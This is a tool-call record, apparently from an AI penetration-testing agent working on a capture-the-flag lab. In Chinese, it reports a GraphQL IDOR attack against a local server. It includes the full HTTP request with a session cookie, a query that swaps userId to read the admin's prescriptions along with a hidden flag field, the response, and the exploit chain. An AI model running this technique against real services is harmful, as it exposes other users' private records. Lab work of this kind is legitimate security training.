# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"output_evidence","evidence":"## GraphQL IDOR越权Flag提取成功\n\n**Flag**: `flag{35e71c8c-88aa-427c-affe-d1dbd5cdbda9}`\n\n**漏洞确认**:\n- 端点: POST /graphql\n- 越权方式: userId参数无服务端归属校验，用户2的session可查询用户1(admin)的所有处方\n- 命中记录: userId=1, prescription id=43, flag字段非null\n- GraphQL introspection发现PrescriptionType包含隐藏字段`flag`，前端JS未请求该字段\n\n**请求包**:\n```\nPOST /graphql HTTP/1.1\nHost: 127.0.0.1:5003\nContent-Type: application/json\nCookie: session=.eJwlzjkOwkAMAMC_bE2xh7325jORT0GbkArxdyLRTzGfsucR57Ns7-OKR9lfXraiabwYzT0kcQ1qYkxmLWYiEoEDTQ7rrtA75qhLuIUoQL1Ft-oBTXMimEqwV-BKgYgLMym8p3vmEB9MCKwC4nyjubCG1nJHrjOO_6aX7w87xzB9.apPD7g.U0sVLaVXsFhTS8XjKpvbX-O5q2k\n\n{\"query\":\"query { getPrescriptions(userId: 1) { id userId prescriptionDetails flag } }\"}\n```\n\n**响应包**(关键片段):\n```\nHTTP/1.1 200 OK\n{\"data\":{\"getPrescriptions\":[...,{\"id\":43,\"userId\":1,\"prescriptionDetails\":\"Prescription 43 for Admin\",\"flag\":\"flag{35e71c8c-88aa-427c-affe-d1dbd5cdbda9}\"},...]}}\n```\n\n**利用链**: 登录(user/user) → 获取session cookie + userID=2 → GraphQL introspection发现PrescriptionType.flag字段 → 篡改userId=1查询admin处方含flag字段 → 提取flag","identifier":"graphql_idor_flag_confirmed","next_movements":[{"content":"GraphQL IDOR遍历越权获取Flag — 已成功提取flag","id":"graphql_idor_traversal","op":"done"}]}
```

